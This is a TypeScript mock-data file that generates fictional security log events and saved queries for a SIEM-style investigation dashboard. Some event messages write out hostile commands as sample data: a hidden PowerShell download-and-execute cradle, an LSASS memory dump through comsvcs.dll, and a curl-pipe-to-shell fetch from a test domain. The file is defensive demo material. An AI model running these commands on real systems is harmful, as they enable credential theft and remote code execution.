/**
 * Dummy log events for Investigate › Log Discovery (fictional hosts, documentation IP ranges, *.example / *.test domains).
 * Hosts map to Discover assets ast-001…; some events carry a threat id THR-1001….
 */

export type LogSeverity = 'critical' | 'high' | 'medium' | 'low' | 'info'

export interface LogEvent {
  id: string
  '@timestamp': string
  'host.name': string
  'asset.id': string
  'event.source': string
  'event.code': string
  'event.action': string
  'process.name'?: string
  'user.name'?: string
  'source.ip': string
  'destination.ip'?: string
  'dns.question.name'?: string
  'file.path'?: string
  'threat.id'?: string
  'organization.name': string
  severity: LogSeverity
  message: string
}

export interface SavedQuery {
  id: string
  name: string
  query: string
  range: string
  createdBy: string
  createdAt: string
}

const hosts = ['WIN-FIN-023', 'WIN-FIN-022', 'WIN-FIN-020', 'WIN-HR-017', 'WIN-HR-016', 'SRV-DC-01', 'SRV-WEB-04', 'LNX-DB-02', 'MAC-DES-08', 'WIN-OPS-031', 'SRV-FS-03', 'LNX-GW-01']
const users = ['a.sami', 'l.haddad', 'o.khalid', 's.alqahtani', 'svc_backup', 'SYSTEM', 'root']
const orgs = ['Nexus Financial', 'Najd Energy', 'Gulf Retail', 'Nimbus Health']

type Tpl = Omit<LogEvent, 'id' | '@timestamp' | 'host.name' | 'asset.id' | 'source.ip' | 'organization.name'> & { weight: number }

const templates: Tpl[] = [
  { weight: 9, 'event.source': 'Windows Security', 'event.code': '4624', 'event.action': 'logon-success', 'user.name': 'a.sami', severity: 'info', message: 'An account was successfully logged on (logon type 3).' },
  { weight: 5, 'event.source': 'Windows Security', 'event.code': '4625', 'event.action': 'logon-failed', 'user.name': 'svc_backup', severity: 'medium', message: 'An account failed to log on: unknown user name or bad password.' },
  { weight: 4, 'event.source': 'Sysmon', 'event.code': '1', 'event.action': 'process-created', 'process.name': 'powershell.exe', 'user.name': 'l.haddad', severity: 'high', message: 'Process created: powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString(...)' },
  { weight: 3, 'event.source': 'Sysmon', 'event.code': '1', 'event.action': 'process-created', 'process.name': 'rundll32.exe', 'user.name': 'SYSTEM', severity: 'critical', 'threat.id': 'THR-1001', message: 'Process created: rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 lsass.dmp full' },
  { weight: 6, 'event.source': 'Sysmon', 'event.code': '11', 'event.action': 'file-created', 'process.name': 'wizard.exe', 'file.path': 'C:\\Users\\Public\\Microsoft\\wizard.exe', severity: 'high', 'threat.id': 'THR-1003', message: 'File created: C:\\Users\\Public\\Microsoft\\wizard.exe' },
  { weight: 7, 'event.source': 'DNS', 'event.code': 'query', 'event.action': 'dns-query', 'process.name': 'svchost.exe', 'dns.question.name': 'cdn-update.example', severity: 'medium', message: 'DNS query for cdn-update.example (A) resolved to 203.0.113.24' },
  { weight: 8, 'event.source': 'DNS', 'event.code': 'query', 'event.action': 'dns-query', 'process.name': 'chrome.exe', 'dns.question.name': 'intranet.nexus.example', severity: 'info', message: 'DNS query for intranet.nexus.example (A) resolved to 10.10.4.12' },
  { weight: 9, 'event.source': 'Firewall', 'event.code': 'allow', 'event.action': 'connection-allowed', 'destination.ip': '198.51.100.10', severity: 'info', message: 'Outbound TCP 443 allowed to 198.51.100.10' },
  { weight: 4, 'event.source': 'Firewall', 'event.code': 'deny', 'event.action': 'connection-denied', 'destination.ip': '203.0.113.66', severity: 'low', message: 'Outbound TCP 4444 denied to 203.0.113.66 (policy: block-c2-ports)' },
  { weight: 3, 'event.source': 'Linux auditd', 'event.code': 'EXECVE', 'event.action': 'process-started', 'process.name': 'curl', 'user.name': 'root', severity: 'medium', message: 'execve: curl -s http://files-share.test/x.sh | sh' },
  { weight: 2, 'event.source': 'Windows Security', 'event.code': '4698', 'event.action': 'scheduled-task-created', 'process.name': 'schtasks.exe', 'user.name': 'o.khalid', severity: 'high', 'threat.id': 'THR-1005', message: 'A scheduled task was created: \\Microsoft\\Windows\\UpdateCheck' },
  { weight: 3, 'event.source': 'Windows Security', 'event.code': '4720', 'event.action': 'user-created', 'user.name': 's.alqahtani', severity: 'low', message: 'A user account was created: temp_admin' },
]

// Deterministic pseudo-random so the UI is stable between reloads.
let seed = 42
const rnd = () => ((seed = (seed * 16807) % 2147483647) - 1) / 2147483646
const pick = <T,>(xs: T[]) => xs[Math.floor(rnd() * xs.length)]
const weighted = () => {
  const total = templates.reduce((a, t) => a + t.weight, 0)
  let r = rnd() * total
  for (const t of templates) if ((r -= t.weight) <= 0) return t
  return templates[0]
}

const now = Date.now()
export const logEvents: LogEvent[] = Array.from({ length: 640 }, (_, i) => {
  const t = weighted()
  const hi = Math.floor(rnd() * hosts.length)
  // Denser in the last 24 h so short ranges still have data.
  const ageMs = rnd() < 0.45 ? rnd() * 86_400_000 : rnd() * 30 * 86_400_000
  const { weight: _w, ...rest } = t
  void _w
  return {
    ...rest,
    'user.name': rest['user.name'] ? (rnd() < 0.6 ? rest['user.name'] : pick(users)) : undefined,
    id: `evt-${String(i + 1).padStart(5, '0')}`,
    '@timestamp': new Date(now - ageMs).toISOString(),
    'host.name': hosts[hi],
    'asset.id': `ast-${String(hi + 1).padStart(3, '0')}`,
    'source.ip': hosts[hi].startsWith('LNX') ? `192.168.54.${200 + hi}` : `10.10.${hi}.${20 + hi}`,
    'organization.name': orgs[hi % orgs.length],
  }
}).sort((a, b) => b['@timestamp'].localeCompare(a['@timestamp']))

export const savedQueries: SavedQuery[] = [
  { id: 'sq-1', name: 'Failed logons', query: 'event.code:4625', range: '24h', createdBy: 'Ahmed Sami', createdAt: new Date(now - 6 * 86_400_000).toISOString() },
  { id: 'sq-2', name: 'Encoded PowerShell', query: 'process.name:"powershell.exe" AND message:*DownloadString*', range: '7d', createdBy: 'Layla Haddad', createdAt: new Date(now - 12 * 86_400_000).toISOString() },
  { id: 'sq-3', name: 'Suspicious DNS', query: 'event.source:DNS AND NOT dns.question.name:*.nexus.example', range: '7d', createdBy: 'Omar Khalid', createdAt: new Date(now - 20 * 86_400_000).toISOString() },
  { id: 'sq-4', name: 'Blocked C2 ports', query: 'event.action:connection-denied', range: '30d', createdBy: 'Ahmed Sami', createdAt: new Date(now - 25 * 86_400_000).toISOString() },
]

/** Fields listed in the sidebar (in order). */
export const logFields: (keyof LogEvent)[] = [
  'event.source',
  'event.action',
  'event.code',
  'severity',
  'host.name',
  'user.name',
  'process.name',
  'source.ip',
  'destination.ip',
  'dns.question.name',
  'file.path',
  'organization.name',
  'threat.id',
]
